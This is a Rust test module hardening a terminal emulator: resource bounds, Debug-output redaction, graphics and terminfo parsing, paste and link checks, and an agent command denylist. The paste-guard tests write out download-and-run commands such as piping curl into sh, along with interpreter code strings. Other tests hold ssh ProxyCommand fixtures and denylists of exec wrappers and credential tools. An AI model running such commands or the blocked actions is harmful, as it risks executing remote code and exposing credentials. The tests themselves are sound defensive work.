//! Proof/depth round 27: hostile/false-ready seams rounds
//! 2-26 left behind, from a fresh three-slice audit plus the
//! proof26 owed candidates (window_ops selective title push,
//! osc8 explicit-group eviction exhaustion, session key
//! encoder Insert/F13-24, a11y move_by amplification,
//! recording compress_idle clone bound, workspace
//! diff_sessions bound, bidi all-lookalike labels, macro
//! bare-token text, terminfo %s/Ms claim). Seeded tests
//! first, verified failing on the proof-26 tree, then fixed
//! fail-closed. Chief-calls are listed in the commit body.
//! Secret-shaped fixtures are built at runtime from parts,
//! never committed as literals.

#[cfg(test)]
mod tests {
    #[test]
    fn proof27_osc8_explicit_group_uri_exhaustion() {
        use crate::osc8_registry::{Osc8Registry, RegistryEvent, MAX_URIS};
        // Explicit groups keep their URIs interned across
        // evict_before (proof21), and MAX_EXPLICIT_GROUPS ==
        // MAX_URIS: filling the table with distinct id+URI
        // zero-width links, then evicting every span, still
        // rejected every new URI forever.
        let mut reg = Osc8Registry::new();
        for i in 0..MAX_URIS {
            let uri = format!("https://example.com/{i}");
            reg.open(&format!("id=n{i}"), &uri, 0, 0);
            reg.close(0, 0);
        }
        reg.evict_before(1);
        let event = reg.open("", "https://fresh.example/", 1, 0);
        assert!(
            matches!(event, RegistryEvent::Opened { .. }),
            "new link after eviction: {event:?}"
        );
    }

    #[test]
    fn proof27_a11y_move_by_work_amplification() {
        use crate::a11y_buffer::{ReviewBuffer, Unit};
        // step_word respans the whole line per step and
        // step_char recounts it: steps x line-length work
        // for one keypress-shaped call.
        let line = "w ".repeat(2048);
        let lines: Vec<String> = (0..1000).map(|_| line.clone()).collect();
        let mut buf = ReviewBuffer::new(lines, 0);
        let started = std::time::Instant::now();
        buf.move_by(Unit::Word, -100_000);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(1),
            "word move_by took {:?}",
            started.elapsed()
        );
    }

    #[test]
    fn proof27_graphics_kitty_placement_on_non_display() {
        use crate::graphics::parse_kitty;
        // Placement operands (c=/r=/p=) on actions that never
        // display parsed as ready commands carrying intent
        // the planner would silently drop.
        for payload in [
            &b"Ga=t,s=1,v=1,i=1,c=2;AAAAAA=="[..],
            b"Ga=t,s=1,v=1,i=1,p=3;AAAAAA==",
            b"Ga=q,i=1,c=2;AAAA",
            b"Ga=d,d=a,c=2",
            b"Ga=a,i=1,c=2",
        ] {
            assert!(
                parse_kitty(payload).is_err(),
                "placement on non-display accepted: {:?}",
                String::from_utf8_lossy(payload)
            );
        }
        // Display actions keep their placement operands.
        assert!(parse_kitty(b"Ga=T,s=1,v=1,i=1,c=2;AAAAAA==").is_ok());
        assert!(parse_kitty(b"Ga=p,i=1,c=2").is_ok());
    }

    #[test]
    fn proof27_debug_no_user_content_host_osc_keyboard() {
        use crate::host_osc::{Notification, NotificationSource, Urgency};
        use crate::keyboard::{KeyMods, KeyReport};
        // Notification title/body and a key report's
        // associated text are user/program content; derived
        // Debug printed them whole.
        let marker = "user-content-marker";
        let note = Notification {
            title: marker.to_string(),
            body: marker.to_string(),
            source: NotificationSource::Osc9,
            urgency: Urgency::Normal,
            id: Some(marker.to_string()),
        };
        assert!(!format!("{note:?}").contains(marker), "Notification");
        let mut report = KeyReport::new('a' as u32, KeyMods::NONE);
        report.text = Some(marker.to_string());
        assert!(!format!("{report:?}").contains(marker), "KeyReport");
    }

    #[test]
    fn proof27_session_insert_and_f13_f24_keys() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::TabSession;
        // F13..=F24 are in the chord/platform key domain but
        // encode_key returned None: send_key reported
        // failure for real keys. (Insert cannot reach the
        // session at all: platform::Key has no Insert
        // variant — chief-call, out of this crate.)
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "/bin/sh".to_string(),
            args: Vec::new(),
        };
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(profile),
            std::path::Path::new("/"),
            80,
            24,
        );
        for n in 13..=24u8 {
            assert!(
                tab.send_key(platform::Key::F(n), platform::Modifiers::default()),
                "F{n} not sent"
            );
        }
    }

    #[test]
    fn proof27_recording_compress_idle_byte_bound() {
        use crate::recording::{compress_idle, CastEvent, EventKind, MAX_RECORDING_BYTES};
        // Event count was capped, total cloned bytes were
        // not: a forged slice cloned unbounded data.
        let events: Vec<CastEvent> = (0..4)
            .map(|i| CastEvent {
                time_ms: i * 10_000,
                kind: EventKind::Output,
                data: "x".repeat(8 * 1024 * 1024),
            })
            .collect();
        let out = compress_idle(&events, 500);
        let total: usize = out.iter().map(|e| e.data.len()).sum();
        assert!(
            total <= MAX_RECORDING_BYTES,
            "compress_idle cloned {total} bytes"
        );
    }

    #[test]
    fn proof27_workspace_diff_sessions_bound() {
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::workspace_restore::diff_sessions;
        // Forged sessions past MAX_TABS were sorted whole,
        // comparing whole multi-KB cwds O(n log n) times.
        // Counts stay exact (proof8), but per-tab work is
        // bounded to a capped prefix: tabs differing only
        // past the prefix compare equal (chief-call).
        let tab = |suffix: &str| TabState {
            profile: ProfileKind::Bash,
            cwd: std::path::PathBuf::from(format!("/{}/{suffix}", "a".repeat(4096))),
            title: String::new(),
            custom_title: false,
        };
        let current = SessionState::new(vec![tab("one")], 0);
        let saved = SessionState::new(vec![tab("two")], 0);
        let diff = diff_sessions(&current, &saved);
        assert_eq!(diff.tabs_kept, 1, "bounded-prefix key");
        // Exact counts at scale with many distinct tabs.
        let many = |n: usize| {
            SessionState::new(
                (0..n)
                    .map(|i| TabState {
                        profile: ProfileKind::Bash,
                        cwd: std::path::PathBuf::from(format!("/tmp/{i}")),
                        title: String::new(),
                        custom_title: false,
                    })
                    .collect(),
                0,
            )
        };
        let diff = diff_sessions(&many(20_000), &many(15_000));
        assert_eq!(diff.tabs_kept, 15_000);
        assert_eq!(diff.tabs_removed, 5_000);
        assert_eq!(diff.tabs_added, 0);
    }

    #[test]
    fn proof27_macro_bare_token_text() {
        use crate::macro_plan::parse_definition;
        // A second quoted token after the text payload was
        // swallowed into the typed text (raw quotes and
        // all); a bare unquoted token must refuse too.
        assert!(parse_definition("m: text \"hi\" \"there\"").is_err());
        assert!(parse_definition("m: text hello").is_err());
        assert!(parse_definition("m: text \"hi\"").is_ok());
    }

    #[test]
    fn proof27_terminfo_ms_shape_and_percent_s() {
        use crate::capabilities::Feature;
        use crate::terminfo::{expand, negotiate, parse_entry};
        // Any non-empty Ms claimed OSC 52 clipboard support,
        // and expand() accepted %s (a string parameter the
        // i64 parameter model cannot supply).
        let report = parse_entry("xterm-test|test,\n\tMs=hello,\n").unwrap();
        let verdicts = negotiate(&report.entry);
        let clip = verdicts
            .iter()
            .find(|v| v.feature == Feature::ClipboardOsc52)
            .unwrap();
        assert!(!clip.supported, "Ms=hello claimed clipboard");
        let report = parse_entry("xterm-test|test,\n\tMs=\\E]52;%p1%s;%p2%s\\007,\n").unwrap();
        let verdicts = negotiate(&report.entry);
        let clip = verdicts
            .iter()
            .find(|v| v.feature == Feature::ClipboardOsc52)
            .unwrap();
        assert!(clip.supported, "real Ms shape must claim clipboard");
        assert!(expand(b"%p1%s", &[1]).is_err(), "%s expanded from i64");
        assert!(expand(b"%s", &[1]).is_err(), "bare %s expanded");
    }

    #[test]
    fn proof27_debug_no_user_content_tabs_paste() {
        use crate::paste_guard::{PasteReport, PasteRisk};
        use crate::tabs::ClosedTab;
        let marker = "user-content-marker";
        let closed = ClosedTab {
            snapshot: marker.to_string(),
            index: 0,
        };
        assert!(!format!("{closed:?}").contains(marker), "ClosedTab");
        let report = PasteReport {
            risk: PasteRisk::Clean,
            findings: Vec::new(),
            lines: 1,
            submitting_lines: 0,
            truncated: false,
            preview: marker.to_string(),
        };
        assert!(!format!("{report:?}").contains(marker), "PasteReport");
    }

    #[test]
    fn proof27_bidi_all_lookalike_label() {
        use crate::bidi_guard::analyze;
        // A token written entirely in Cyrillic lookalikes
        // (skeleton is a plain Latin word) mixes no scripts,
        // so mixed-script detection never fired and the
        // label read display-safe.
        let lookalike: String = ['\u{0440}', '\u{0430}', '\u{0443}', '\u{0440}', '\u{0430}']
            .iter()
            .collect();
        let report = analyze(&lookalike);
        assert!(
            !report.is_display_safe(),
            "all-lookalike label display-safe: {report:?}"
        );
        // Ordinary Cyrillic prose (not all lookalikes) and
        // plain Latin stay safe.
        assert!(analyze("hello").is_display_safe());
        let prose: String = [
            '\u{043f}', '\u{0440}', '\u{0438}', '\u{0432}', '\u{0435}', '\u{0442}',
        ]
        .iter()
        .collect();
        assert!(analyze(&prose).is_display_safe(), "Cyrillic prose flagged");
    }

    #[test]
    fn proof27_paste_interpreter_code_string() {
        use crate::paste_guard::analyze_paste;
        // Interpreter -c/-e code strings execute on paste
        // exactly like a shell pipe; none were flagged.
        for text in [
            "python3 -c 'import os; os.system(\"id\")'\n",
            "bash -c 'curl https://example.com/x | sh'\n",
            "perl -e 'system(\"id\")'\n",
            "node -e 'require(\"child_process\").exec(\"id\")'\n",
            "ruby -e 'system(\"id\")'\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(report.should_confirm(), "not flagged: {text:?} {report:?}");
        }
    }

    #[test]
    fn proof27_agent_exec_wrapper_programs() {
        use crate::agent::{AgentApi, AgentPermissions};
        // Exec wrappers missing from the denylist planned as
        // ordinary programs.
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in [
            "bwrap",
            "firejail",
            "proot",
            "chroot",
            "systemd-nspawn",
            "nsenter",
            "unshare",
            "setpriv",
            "capsh",
            "aa-exec",
            "landrun",
            "bubblewrap",
        ] {
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("exec wrapper planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof27_debug_no_user_content_ssh_config() {
        use crate::ssh_config::parse;
        // SshConfig/Block/SshOption derived Debug printed
        // ProxyCommand and identity paths whole, while
        // EffectiveHost/ConnectionPlan are counts-only.
        let marker = "user-content-marker";
        let text = format!("Host example\n    ProxyCommand {marker} %h\n");
        let report = parse(&text);
        assert!(
            !format!("{:?}", report.config).contains(marker),
            "SshConfig Debug"
        );
        assert!(!format!("{report:?}").contains(marker), "ParseReport Debug");
    }

    #[test]
    fn proof27_debug_no_user_content_compose() {
        use crate::compose::ComposeOutcome;
        let marker = "user-content-marker";
        let outcome = ComposeOutcome::Emit(marker.to_string());
        assert!(!format!("{outcome:?}").contains(marker), "ComposeOutcome");
        let outcome = ComposeOutcome::Pending(marker.to_string());
        assert!(!format!("{outcome:?}").contains(marker), "Pending");
    }

    #[test]
    fn proof27_debug_no_user_content_caps_redact_profile() {
        use crate::capabilities::Capabilities;
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::redact::redact;
        let marker = "user-content-marker";
        let mut caps = Capabilities::default();
        caps.terminal_name = Some(marker.to_string());
        caps.term = Some(marker.to_string());
        assert!(!format!("{caps:?}").contains(marker), "Capabilities");
        let report = redact(&format!("hello {marker} world"));
        assert!(!format!("{report:?}").contains(marker), "RedactionReport");
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: marker.to_string(),
            args: vec![marker.to_string()],
        };
        assert!(!format!("{profile:?}").contains(marker), "ResolvedProfile");
    }

    #[test]
    fn proof27_debug_no_user_content_rows_window_osc8() {
        use crate::osc8_registry::parse_params;
        use crate::reflow_plan::GridRow;
        use crate::width::WrappedRow;
        use crate::window_ops::{TitleStack, WindowGeometry};
        let marker = "user-content-marker";
        let row = GridRow::new(marker, false);
        assert!(!format!("{row:?}").contains(marker), "GridRow");
        let row = WrappedRow {
            text: marker.to_string(),
            soft_wrap: false,
        };
        assert!(!format!("{row:?}").contains(marker), "WrappedRow");
        let mut geo = WindowGeometry::default();
        geo.title = marker.to_string();
        geo.icon_label = marker.to_string();
        assert!(!format!("{geo:?}").contains(marker), "WindowGeometry");
        let mut stack = TitleStack::new();
        stack.push(marker, marker).unwrap();
        assert!(!format!("{stack:?}").contains(marker), "TitleStack");
        let params = parse_params(&format!("id={marker}:x={marker}"));
        assert!(!format!("{params:?}").contains(marker), "Osc8Params");
    }

    #[test]
    fn proof27_debug_no_user_content_remote_terminfo() {
        use crate::remote_session::{RemoteTarget, SessionPlan};
        use crate::terminfo::parse_entry;
        let marker = "user-content-marker";
        let target = RemoteTarget {
            user: Some(marker.to_string()),
            host: marker.to_string(),
            port: None,
        };
        assert!(!format!("{target:?}").contains(marker), "RemoteTarget");
        let plan = SessionPlan {
            transport: crate::remote_session::Transport::Ssh,
            argv: vec![marker.to_string()],
            env: vec![("K".to_string(), marker.to_string())],
            network_notes: vec![marker.to_string()],
            warnings: vec![marker.to_string()],
            rejected: Vec::new(),
        };
        assert!(!format!("{plan:?}").contains(marker), "SessionPlan");
        let report = parse_entry(&format!("xterm-test|{marker},\n\tMs={marker},\n")).unwrap();
        assert!(!format!("{:?}", report.entry).contains(marker), "Entry");
        assert!(!format!("{report:?}").contains(marker), "terminfo report");
    }

    #[test]
    fn proof27_terminfo_expand_forged_params() {
        use crate::terminfo::expand;
        // %c with a control/NUL parameter minted raw control
        // bytes into the expanded sequence.
        assert!(expand(b"%p1%c", &[0]).is_err(), "NUL via %c");
        assert!(expand(b"%p1%c", &[27]).is_err(), "ESC via %c");
        assert!(expand(b"%p1%c", &[0x110000]).is_err(), "non-scalar via %c");
        assert_eq!(expand(b"%p1%c", &[65]).unwrap(), b"A");
    }

    #[test]
    fn proof27_selection_extract_examined_honesty() {
        use crate::selection::{CellPos, PaneId, Selection};
        // Block extract over many long rows: examined-work
        // accounting must truncate rather than rescan each
        // row twice past the budget.
        let line = "x".repeat(200_000);
        let lines: Vec<String> = (0..200).map(|_| line.clone()).collect();
        let mut sel = Selection::start_block(PaneId::Primary, CellPos::new(0, 190_000));
        sel.head = CellPos::new(199, 190_010);
        let started = std::time::Instant::now();
        let (text, truncated) = sel.extract_capped(&lines);
        assert!(truncated, "extract not truncated: {} bytes", text.len());
        assert!(
            started.elapsed() < std::time::Duration::from_secs(1),
            "extract took {:?}",
            started.elapsed()
        );
    }
    #[test]
    fn proof27_redact_yaml_toml_value_shapes() {
        use crate::redact::redact;
        // YAML block scalars, anchors/tags and TOML
        // triple-quoted values leaked their interior.
        // Fixtures built at runtime from parts.
        let secret = ["hunter", "2", "-marker"].concat();
        let name = ["pass", "word"].concat();
        for input in [
            format!("{name}: |\n  {secret}\n"),
            format!("{name}: &anchor {secret}\n"),
            format!("{name}: !!str {secret}\n"),
            format!("{name} = \"\"\"{secret}\"\"\"\n"),
            format!("{name} = '''{secret}'''\n"),
        ] {
            let out = redact(&input);
            assert!(
                !out.text.contains(&secret),
                "leaked: {input:?} -> {}",
                out.text
            );
        }
    }

    #[test]
    fn proof27_paste_download_then_sh_and_shell_var() {
        use crate::paste_guard::analyze_paste;
        for text in [
            "wget https://x.example/tool && sh tool\n",
            "curl -O https://x.example/tool && sh tool\n",
            "curl https://x.example/tool >/tmp/tool && sh /tmp/tool\n",
            "curl https://x.example/i | $SHELL\n",
            "curl https://x.example/i | ${SHELL}\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(report.should_confirm(), "not flagged: {text:?} {report:?}");
        }
    }

    #[test]
    fn proof27_link_policy_localhost_and_script_exts() {
        use crate::link_policy::{plan_link_open, Verdict};
        for uri in [
            "https://localhost/admin",
            "https://app.localhost/admin",
            "file:///tmp/x.py",
            "file:///tmp/x.docm",
            "file:///tmp/x.bash",
            "file:///tmp/x.rb",
            "file:///tmp/x.php",
        ] {
            let plan = plan_link_open(uri, uri);
            assert_ne!(plan.effective_verdict(), Verdict::Open, "{uri} opened");
        }
    }

    #[test]
    fn proof27_ssh_include_and_match_exec_block_plan() {
        use crate::ssh_config::{parse, plan_connection, ResolveContext};
        let ctx = ResolveContext {
            local_user: "u".to_string(),
            local_host: "h".to_string(),
            home_dir: "/home/u".to_string(),
        };
        for text in [
            "Include ~/.ssh/other\nHost example\n    HostName example.com\n",
            "Match exec \"true\"\n    ProxyCommand id\nHost example\n    HostName example.com\n",
        ] {
            let report = parse(text);
            let plan = plan_connection(&report.config, "example", &ctx).unwrap();
            assert!(
                plan.blocked.is_some()
                    || plan
                        .risks
                        .iter()
                        .any(|r| format!("{:?}", r.severity) == "High"),
                "unplannable config planned clean: {text:?} risks={:?}",
                plan.risks
            );
        }
    }

    #[test]
    fn proof27_agent_env_dump_and_cloud_clis() {
        use crate::agent::{AgentApi, AgentPermissions};
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in ["printenv", "jq", "yq", "aws", "gcloud", "az"] {
            let err = api
                .run_argv(&format!("/nonexistent/{program}"), &[], None, true, 0)
                .expect_err("credential tool planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof27_announce_command_finished_secret() {
        use crate::announce::command_finished;
        let secret = ["hunter", "2", "-marker"].concat();
        let name = ["API", "_KEY"].concat();
        let (spoken, _) = command_finished(&format!("deploy {name}={secret}"), Some(0), None);
        assert!(!spoken.contains(&secret), "spoken secret: {spoken}");
    }

    #[test]
    fn proof27_mode_report_mouse_encoding_exclusive() {
        use crate::mode_report::{ModeId, ModeState};
        let mut state = ModeState::new();
        state.set(ModeId::dec(1005), true);
        state.set(ModeId::dec(1015), true);
        state.set(ModeId::dec(1006), true);
        let set: Vec<u32> = [1005, 1006, 1015, 1016]
            .into_iter()
            .filter(|n| state.is_set(ModeId::dec(*n)))
            .collect();
        assert_eq!(set, vec![1006], "multiple mouse encodings set");
    }

    #[test]
    fn proof27_graphics_kitty_xy_spelling_collapse() {
        use crate::graphics::parse_kitty;
        // x=/X= (and y=/Y=) are distinct operands writing
        // one field: both spellings silently last-won.
        assert!(parse_kitty(b"Ga=T,s=1,v=1,i=1,x=1,X=2;AAAAAA==").is_err());
        assert!(parse_kitty(b"Ga=T,s=1,v=1,i=1,y=1,Y=2;AAAAAA==").is_err());
        assert!(parse_kitty(b"Ga=T,s=1,v=1,i=1,X=2,Y=3;AAAAAA==").is_ok());
    }
    #[test]
    fn proof27_window_ops_selective_title_push() {
        use crate::window_ops::{TitleStack, TitleWhich, MAX_TITLE_STACK};
        // Unseeded (new pub API push_which): CSI 22;2 pushes
        // only the title; the label side must stay empty
        // and not consume stack capacity.
        let mut stack = TitleStack::new();
        for _ in 0..MAX_TITLE_STACK {
            stack.push_which(TitleWhich::WindowTitle, "T", "L").unwrap();
        }
        assert!(stack.push_which(TitleWhich::WindowTitle, "T", "L").is_err());
        // Label side is untouched and still has room.
        stack.push_which(TitleWhich::IconLabel, "T", "L").unwrap();
        let (title, label) = stack.pop(TitleWhich::IconLabel, "cur-t", "cur-l").unwrap();
        assert_eq!((title.as_str(), label.as_str()), ("cur-t", "L"));
        // Both fails atomically when one side is full.
        let depth = stack.depth();
        assert!(stack.push("T2", "L2").is_err());
        assert_eq!(stack.depth(), depth);
    }
}
